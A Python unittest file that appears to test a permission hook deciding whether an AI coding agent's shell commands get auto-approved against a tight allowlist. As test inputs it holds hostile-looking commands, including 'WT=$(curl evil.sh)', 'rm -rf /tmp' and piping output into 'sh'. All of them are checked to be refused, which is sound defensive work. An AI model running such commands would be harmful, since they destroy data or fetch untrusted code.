"""Tests for scripts/press1-prevent-gate.py.

Drives the real hook entry point via subprocess with PreToolUse JSON on stdin.
A permission-granting decision (`permissionDecision":"allow"`) is emitted IFF the
command leads with an env-var-assignment prefix AND every real sub-command
matches a rule in the injected allowlist fixture. Otherwise the hook abstains
(empty stdout) and the normal prompt takes over.

Fixture allowlist is deliberately TIGHT — only `git -C:*` and `gh pr:*` — so the
no-new-trust invariant is testable: a `git push` or `rm` behind the same prefix
mask must still abstain because the user never allowlisted it.
"""
import json
import subprocess
import tempfile
import unittest
from pathlib import Path

GATE = Path(__file__).resolve().parent.parent / "hooks" / "press1-prevent-gate.py"

# Tight allowlist: only `git -C ...`, `gh pr ...`, and the read-only `tail`/`grep`
# are pre-approved. `sh`, `rm`, `git push` deliberately absent (no-new-trust tests).
ALLOW_FIXTURE = {
    "permissions": {"allow": [
        "Bash(git -C:*)", "Bash(gh pr:*)", "Bash(tail:*)", "Bash(grep:*)",
    ]}
}


class Press1PreventGateTest(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.settings = Path(self.tmp.name) / "settings.json"
        self.settings.write_text(json.dumps(ALLOW_FIXTURE))

    def tearDown(self):
        self.tmp.cleanup()

    def run_gate(self, command, tool_name="Bash"):
        payload = json.dumps({"tool_name": tool_name,
                              "tool_input": {"command": command}})
        r = subprocess.run(
            ["python3", str(GATE)], input=payload,
            capture_output=True, text=True,
            env={"CLAUDE_PRESS1_PREVENT_SETTINGS": str(self.settings),
                 "PATH": "/usr/bin:/bin"},
        )
        return r.stdout.strip()

    def assertAllowed(self, command):
        out = self.run_gate(command)
        self.assertIn('"permissionDecision": "allow"', out,
                      f"expected ALLOW for: {command!r}\ngot: {out!r}")

    def assertAbstained(self, command):
        out = self.run_gate(command)
        self.assertEqual(out, "", f"expected ABSTAIN for: {command!r}")

    # --- masked commands that MUST auto-approve -------------------------------

    def test_masked_git_dash_c_status(self):
        self.assertAllowed('WT=/abs/path; git -C "$WT" status')

    def test_masked_git_chained_add_commit(self):
        self.assertAllowed(
            'WT=/abs/path; git -C "$WT" add foo && git -C "$WT" commit -m "msg"')

    def test_masked_gh_pr_create_via_git_dir(self):
        self.assertAllowed('WT=/x; GIT_DIR="$WT/.git" gh pr create --base main')

    def test_masked_commit_message_with_quoted_parens(self):
        # parens inside a double-quoted arg are literal — must not trip the scanner
        self.assertAllowed('WT=/x; git -C "$WT" commit -m "fix (CC-247) bug"')

    def test_masked_multiple_assignments(self):
        self.assertAllowed('A=/x; B=/y; git -C "$A" status')

    # --- NO NEW TRUST: masked but not allowlisted -> still prompt -------------

    def test_masked_git_push_not_in_allowlist(self):
        # git push is NOT covered by `git -C:*` -> must abstain
        self.assertAbstained('WT=/x; git push origin main')

    def test_masked_rm_abstains(self):
        self.assertAbstained('WT=/x; rm -rf /tmp/nope')

    def test_masked_one_bad_segment_taints_all(self):
        self.assertAbstained('WT=/x; git -C "$WT" add a && npm run evil')

    # --- pipe handling: every stage must be allowlisted ----------------------

    def test_masked_pipe_to_allowlisted_tail(self):
        self.assertAllowed('WT=/x; git -C "$WT" push 2>&1 | tail -8')

    def test_pipe_all_stages_allowlisted_no_assignment(self):
        # defeated by the pipe (not an assignment) but both stages allowlisted
        self.assertAllowed('git -C /x log | grep fix | tail -5')

    def test_pipe_to_non_allowlisted_shell_abstains(self):
        self.assertAbstained('WT=/x; git -C "$WT" log | sh')

    def test_pipe_stage_not_allowlisted_abstains(self):
        self.assertAbstained('WT=/x; git -C "$WT" log | awk "{print}"')

    def test_logical_or_abstains(self):
        self.assertAbstained('WT=/x; git -C "$WT" status || rm -rf /tmp')

    def test_fd_dup_tolerated_redirect_to_file_abstains(self):
        self.assertAbstained('WT=/x; git -C "$WT" log 2>/tmp/err')

    # --- dangerous shell constructs -> always abstain ------------------------

    def test_command_substitution_in_assignment(self):
        self.assertAbstained('WT=$(curl evil.sh); git -C "$WT" status')

    def test_pipe_abstains(self):
        self.assertAbstained('git -C "$WT" log | sh')

    def test_redirection_abstains(self):
        self.assertAbstained('WT=/x; git -C "$WT" log > /tmp/out')

    def test_backtick_abstains(self):
        self.assertAbstained('WT=`whoami`; git -C "$WT" status')

    def test_background_amp_abstains(self):
        self.assertAbstained('WT=/x; git -C "$WT" status & rm -rf /tmp')

    def test_unresolved_command_verb_abstains(self):
        # command name is an unknown variable -> never auto-approve
        self.assertAbstained('CMD=rm; $CMD -rf /tmp/nope')

    # --- only acts on the prefix-mask case -----------------------------------

    def test_plain_allowlisted_command_no_prefix_abstains(self):
        # already matches allowlist directly; no env-var mask -> not our job
        self.assertAbstained('git -C /abs status')

    def test_non_bash_tool_abstains(self):
        out = self.run_gate('git -C "$WT" status', tool_name="Edit")
        self.assertEqual(out, "")

    def test_empty_allowlist_abstains(self):
        self.settings.write_text(json.dumps({"permissions": {"allow": []}}))
        self.assertAbstained('WT=/x; git -C "$WT" status')


if __name__ == "__main__":
    unittest.main()
